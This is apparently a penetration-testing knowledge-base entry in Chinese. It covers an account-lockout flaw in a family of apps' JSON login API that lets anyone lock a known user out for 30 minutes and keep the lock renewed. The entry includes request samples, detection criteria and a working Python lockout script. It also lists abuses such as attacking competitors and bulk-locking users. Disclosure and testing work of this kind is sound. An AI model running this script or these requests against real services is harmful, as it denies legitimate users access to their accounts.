# zzpk 系 App JSON 登录 API：无验证码/无 IP 限流 + 10 次失败硬锁 30 分钟 → 定向锁号 DoS

> 关联：同接口的账号枚举与「剩余尝试次数」泄露见库内条目 1060
> （`zzpk-系-app-json-api-api-user-accountlogin-phonelogin-email`）。本条只讲**锁定策略被反向利用成 DoS**，
> 以及锁态的跨前端域共享 / 续锁。

## 1. 漏洞本质

登录面同时具备两个特性：

1. **防护缺失**：无图形验证码、无短信、无 IP 级频率限制，任何匿名请求都能直达口令比对；
2. **防护过度**：服务端对**单账号**执行「累计 10 次失败 → 硬锁 30 分钟」，且把剩余尝试次数明文回显。

两者组合后，锁定的受害者变成账号本人，而攻击者零成本：只要知道一个真实注册号，
用 10 个错误口令就能把该账号锁死 30 分钟，且在锁定期内继续投递可续锁。
锁态按**租户用户库**存放，对该租户全部前端域共享，因此从任意一个前端入口即可把用户在
所有同租户站点上一起锁死。

对应 CWE-307（认证尝试次数限制不当）+ CWE-799（交互频率控制不当）。

## 2. 前置条件

- 目标前端域 HTTPS 可达；接口为自研 JSON API，响应统一信封 `{"code":0,"data":[],"msg":"..."}`。
- 入口：`POST /api/user/accountLogin`（账号面）与 `POST /api/user/phoneLogin`（手机号面）。
- 请求头必须同时带：

  ```http
  Host: <TARGET_DOMAIN>
  Front-Host: <TARGET_DOMAIN>
  Content-Type: application/json
  ```

  该路由在前端 whiteList 中，**不校验 ts/sign 签名**，只靠 `Front-Host` 选前端。
  缺 `Front-Host` 常见表现为签名校验失败 / 404 / 走错前端分支。
- 零 Cookie / 零 Token / 零验证码。可用 `getRegisterSetting` 的
  `switch_login_image_verify_code=0` 确认登录未开图验（字段名各站可能不同，以响应为准）。
- 需要知道一个**真实存在**的账号标识：本族为 12 位「`92` + 10 位本地手机号」，
  也可改用 `phoneLogin` 的 `phone` + `phone_prefix`。
- 本机有 TUN / 全局代理时：`curl --noproxy '*'`，`requests(trust_env=False)`，
  否则可能拿到代理拦截页造成误判。

## 3. 请求与响应（实测样本，账号/口令已脱敏）

### 3.1 存在的账号 + 错误口令（剩余次数泄露）

```http
POST /api/user/accountLogin HTTP/1.1
Host: <TARGET_DOMAIN>
Content-Type: application/json
Front-Host: <TARGET_DOMAIN>

{"username":"<KNOWN_ACCOUNT>","password":"<WRONG>","captcha_key":"","verify_code":""}
```

```http
HTTP/1.1 200
Content-Length: 114

{"code":0,"data":[],"msg":"لاگ ان پاس ورڈ غلط ہے، آپ کے پاس 7 مواقع باقی ہیں"}
```

msg 含义：**「登录密码错误，你还剩 7 次机会」**。
实测中该账号此前已有消耗，故从 7 起算；新账号首次失败通常显示 9。

### 3.2 连续尝试 → 剩余次数逐发递减

同一请求，串行间隔 3.2s，依次换错误口令：

```
剩余次数：6 → 5 → 4 → 3 → 2 → 1
每发：HTTP 200 / 114B
```

### 3.3 该窗口第 10 次失败 → 账号硬锁 30 分钟

```http
POST /api/user/accountLogin HTTP/1.1
Host: <TARGET_DOMAIN>
Content-Type: application/json
Front-Host: <TARGET_DOMAIN>

{"username":"<KNOWN_ACCOUNT>","password":"<WRONG_10>","captcha_key":"","verify_code":""}
```

```http
HTTP/1.1 200
Content-Length: 248

{"code":0,"data":[],"msg":"آپ کا اکاؤنٹ لاک ہو گیا ہے اور 30 منٹ میں خودکار طور پر ان لاک ہو جائے گا، براہ کرم 24 گھنٹے آن لائن کسٹمر سروس سے رابطہ کریں۔"}
```

msg 含义：**「你的账号已被锁定，将在 30 分钟后自动解锁，请联系 24 小时在线客服」**。

> 注意阈值：锁定是在**第 10 次失败那一发**就返回，不是第 11 发。
> 即剩余次数 1 → 下一发即锁（共 10 次失败）。

### 3.4 锁态跨同租户前端域共享

锁定后立即对同租户其它前端主机复测（同一 body，`Front-Host` 取各自域）：

```http
POST https://<SAME_TENANT_FRONT_1>/api/user/accountLogin
POST https://<SAME_TENANT_FRONT_2>/api/user/accountLogin
```

两处均返回：

```http
HTTP/1.1 200 / 248B
{"code":0,"data":[],"msg":"...30 منٹ..."}   # 倒计时显示 28 منٹ
```

结论：锁态存于**租户用户库**，对该租户全部前端域共享。
从任意一个入口锁死，等于把该用户在所有同租户站点上一起锁死。

### 3.5 锁定期内继续投递 → 可续锁

锁后约 20 分钟再次投递同一账号，仍返回锁定文案且倒计时未走完；
说明锁定期内继续请求会命中锁定分支并重新计时，反复投递即可**无限续锁**。
（不同版本是否严格重置计时需按目标复测，判据是倒计时是否被拉回接近 30 分钟。）

### 3.6 阴性 / 阳性对照

| 输入 | 响应 | 结论 |
|---|---|---|
| 随机不存在账号 | 200 / 短包 `Account or password error` | 不存在（不进入计数分支） |
| 另一租户的自控测试账号 + 错误口令 | 200 / 114B `… 9 مواقع باقی ہیں` | 同一套判据成立，排除响应格式变化误判 |

## 4. 判据表

| 现象 | 含义 |
|---|---|
| 200 / ~114B / msg 含「N مواقع باقی ہیں」或 "N attempts left" | 账号存在，剩余 N 次 |
| 200 / ~248B / msg 含锁定文案（`منٹ` / locked / unlock） | 账号已锁，按文案分钟数倒计时 |
| 200 / 短包 / `Account or password error` | 账号不存在（或已完全抹平） |
| 429 / 403 / "Too many" | 命中 IP 级限流（本族默认没有） |

判定以 **msg 语义**为主，长度只作辅助；同族有乌尔都语/英语/波斯语多语言版本，
不要硬匹配固定字符串，用「code=0 + 是否出现数字剩余次数 / 锁定关键词」判断。

## 5. 复现脚本骨架

```python
import json, re, time, ssl, urllib.request

DOMAINS = ["<TARGET_DOMAIN>", "<SAME_TENANT_FRONT_1>", "<SAME_TENANT_FRONT_2>"]
PATH    = "/api/user/accountLogin"
ACCOUNT = "<KNOWN_ACCOUNT>"          # 真实存在，测试请用自控账号
WRONG   = ["WrongPass_%02d!" % i for i in range(1, 12)]

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def probe(domain, password):
    body = json.dumps({"username": ACCOUNT, "password": password,
                       "captcha_key": "", "verify_code": ""}).encode()
    req = urllib.request.Request(
        "https://" + domain + PATH, data=body, method="POST",
        headers={"Content-Type": "application/json",
                 "Front-Host": domain,
                 "User-Agent": "<UA>"})
    with urllib.request.urlopen(req, timeout=15, context=ctx) as r:
        return r.status, r.read().decode("utf-8", "replace")

# 1) 递减 + 触发锁定
for i, pw in enumerate(WRONG, 1):
    st, txt = probe(DOMAINS[0], pw)
    print(i, st, len(txt.encode()), txt)
    if "لاک" in txt or "locked" in txt.lower():
        print(">>> 已锁定（第 %d 发）" % i)
        break
    time.sleep(3.2)

# 2) 跨域共享验证
for d in DOMAINS[1:]:
    st, txt = probe(d, "<WRONG_PROBE>")
    print("[cross]", d, st, len(txt.encode()), txt)
```

## 6. 影响与利用面

- **定向锁号 DoS**：知道任一真实注册号即可 10 发把它锁 30 分钟，反复投放可无限续锁；
  锁态跨同租户全部前端域共享，单入口即可全站锁死该用户。
  可用于：客服施压、竞品攻击、把特定用户挤出登录窗口。
- **口令猜测窗口**：反向看，攻击者拿到真实账号后可稳定获得「10 次 / 30 分钟」的尝试窗口，
  且不会触发 IP 封禁——对 6 位以下弱口令、生日/手机尾号类口令仍有实际威胁。
- 不直接产生会话、数据读取或权限提升，属 low 级；
  与账号枚举（KB 1060）串联后可低成本批量锁死指定用户集合。

## 7. 失败 / 误判的常见原因

1. **缺 `Front-Host` 头** → 命中签名校验分支或 404，看不到登录文案；先按 3.1 原样回放。
2. **Content-Type 漏了或写成表单** → 后端解析失败，返回的不是登录分支。
3. **账号已被别人锁住** → 首发就回锁定文案，会误判为「没有剩余次数机制」；换未锁账号复测。
4. **多语言文案漂移** → 不要按固定字符串匹配，按语义 + 数字判断。
5. **`phoneLogin` 缺 `phone_prefix`** → 参数校验失败，不进入存在性判断。
6. **已开图形验证码**（`switch_login_image_verify_code=1`）→ 先返回验证码错误，
   匿名面无法复现锁号节奏，需先取 `captcha_key` / `verify_code`。
7. **并发发送** → 失败计数递增可能非原子，实际消耗次数与发送数不符；判定一律串行。
8. **把锁号当成「无锁定可爆破」** → 本族恰恰是**有**按账号锁定、**无**按 IP 限流；
   两条结论要分开写，别混成「可无限爆破」。